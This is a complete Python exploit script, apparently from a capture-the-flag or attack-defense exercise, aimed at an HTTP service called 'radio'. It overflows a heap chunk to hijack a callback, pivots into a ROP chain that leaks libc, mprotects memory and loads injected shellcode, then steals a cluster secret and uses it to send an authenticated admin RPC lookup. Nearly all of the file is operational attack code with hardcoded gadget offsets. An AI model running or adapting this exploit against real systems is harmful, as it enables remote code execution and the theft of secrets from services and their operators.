#!/usr/bin/env python3
"""v4 in-process exploit: unbounded memcpy into the fixed-size Chunk pool
overflows into the next chunk's `serialize` callback. On the following request
that chunk is acquired and its serialize pointer (front_stack_switch_rdi) is
invoked with rdi = chunk.data, pivoting into the ROP chain we supplied.

Two stages (full RELRO): (1) leak libc, (2) mprotect + read shellcode."""
import os, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
    import v2_inprocess as radio_v2
except Exception:
    import radio, radio_v2
from pwn import context, ELF, p64

context.log_level = "error"; context.arch = "amd64"
_libc_obj = None


def _libc():
    global _libc_obj
    if _libc_obj is None:
        _libc_obj = ELF(os.environ.get("V4_LIBC") or radio.ensure_libc(4), checksec=False)
    return _libc_obj

OFF_DEFAULT_ACTIVE = 0xa2f30
REV_MASK           = 0x9E3779B97F4A7C15
PIVOT_RDI          = 0x78440   # mov rsp,rdi ; ret
POP_RDI_RBP        = 0x7d60f
POP_RSI            = 0x79957
POP_RAX            = 0x114a5b   # pop rax ; pop rbx ; pop rbp ; ret
MOV_RDX_RAX        = 0x791a2
EDX_0x10           = 0xacb77
PLT_WRITE          = 0x6C240
PLT_READ           = 0x6CB20
PLT_FCNTL          = 0x6C3D0
PLT_PAUSE          = 0x6C020
PLT_POLL           = 0x6CBB0
GOT_WRITE          = 0x44b870
SHELL_ADDR         = 0x451000
MPROTECT_PAGE      = 0x451000


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            break
        b += c
    return b


class V4:
    def __init__(self, host=None, port=None):
        self.host = host or os.environ.get("RADIO_HOST", "127.0.0.1")
        self.port = int(port or os.environ.get("RADIO_PORT", "8080"))

    def _login(self):
        import requests, time as _t
        B = "http://%s:%d" % (self.host, self.port)
        s = requests.Session(); s.headers["Connection"] = "close"
        u = "v4%d%d" % (int(_t.time() * 1000) % 10**6, os.getpid() % 1000)
        s.post(B + "/register", json={"username": u, "password": "p"}, timeout=10)
        r = s.post(B + "/login", json={"username": u, "password": "p"}, timeout=10)
        rev = r.json()["revision"]; s.close()
        return rev

    def _open(self):
        return socket.create_connection((self.host, self.port), timeout=10)

    def _read_response(self, s):
        buf = b""
        while b"\r\n\r\n" not in buf:
            c = s.recv(1)
            if not c:
                return b""
            buf += c
        head, _, body = buf.partition(b"\r\n\r\n")
        clen = 0
        for line in head.split(b"\r\n"):
            if line.lower().startswith(b"content-length:"):
                try:
                    clen = int(line.split(b":", 1)[1].strip())
                except Exception:
                    clen = 0
        while len(body) < clen:
            c = s.recv(clen - len(body))
            if not c:
                break
            body += c
        return body

    def _post(self, s, body):
        s.sendall(b"POST /api/echo HTTP/1.1\r\nHost: x\r\n"
                  b"Content-Type: application/octet-stream\r\n"
                  b"Content-Length: %d\r\nConnection: keep-alive\r\n\r\n" % len(body))
        s.sendall(body)

    def _set_rdx(self, E, v):
        if v == 0x10:
            return p64(E + EDX_0x10)
        return (p64(E + POP_RAX) + p64(v) + p64(0) + p64(0)
                + p64(E + MOV_RDX_RAX) + p64(0) + p64(0) + p64(0))

    def leak(self):
        rev = self._login()
        E = (rev ^ REV_MASK) - OFF_DEFAULT_ACTIVE; self.base = E
        c = (p64(E + POP_RDI_RBP) + p64(7) + p64(0)
             + p64(E + POP_RSI) + p64(E + GOT_WRITE)
             + self._set_rdx(E, 0x10) + p64(E + PLT_WRITE)
             + p64(0x4141414141414141))  # crash worker -> master respawns it
        # setup + trigger over ONE keep-alive connection => same worker/pool
        s = self._open(); s.settimeout(8)
        self._post(s, b"A" * 264 + p64(E + PIVOT_RDI)); self._read_response(s)
        self._post(s, c)
        data = _recvn(s, 16); s.close()
        if len(data) < 8:
            raise RuntimeError("leak failed (%d)" % len(data))
        self.libc = struct.unpack("<Q", data[:8])[0] - _libc().symbols["write"]
        return self.libc

    def stage_shellcode(self, shellcode):
        E = self.base; mprotect = self.libc + _libc().symbols["mprotect"]
        c = p64(E + POP_RDI_RBP) + p64(E + MPROTECT_PAGE) + p64(0)
        c += p64(E + POP_RSI) + p64(0x1000)
        c += self._set_rdx(E, 7) + p64(mprotect)
        # non-blocking sweep over candidate fds, wait, then one read pass
        for fd in range(3, 14):
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(4) + self._set_rdx(E, 0x800) + p64(E + PLT_FCNTL)
        c += p64(E + POP_RDI_RBP) + p64(0) + p64(0)
        c += p64(E + POP_RSI) + p64(0)
        c += self._set_rdx(E, 500) + p64(E + PLT_POLL)
        for fd in range(3, 14):
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(E + SHELL_ADDR)
            c += self._set_rdx(E, len(shellcode)) + p64(E + PLT_READ)
        c += p64(E + SHELL_ADDR)
        s = self._open(); s.settimeout(8)
        self._post(s, b"A" * 264 + p64(E + PIVOT_RDI)); self._read_response(s)
        self._post(s, c)
        time.sleep(0.3)
        s.sendall(shellcode)
        s.sendall(b"\xab")
        self.secret = _recvn(s, 64).strip()
        return s


if __name__ == "__main__":
    v = V4()
    print("libc", hex(v.leak()))
    t = v.stage_shellcode(radio_v2.SC2)
    print("shellcode armed")
    print("stolen cluster_secret:", v.secret.decode(errors="replace"))
    ip = radio.auth_ip(radio.find_auth(4))
    t.settimeout(6); t.sendall(socket.inet_aton(ip) + struct.pack("!H", 9001))
    print("connect status", _recvn(t, 1))
    t.sendall(radio.rpc_frame(v.secret, 1, 5, b"admin" + b"\x00" * 27, rid=1))
    hdr = _recvn(t, 56); plen = struct.unpack("<I", hdr[12:16])[0]
    print("LOOKUP resp", (_recvn(t, plen) if plen else b"").hex())
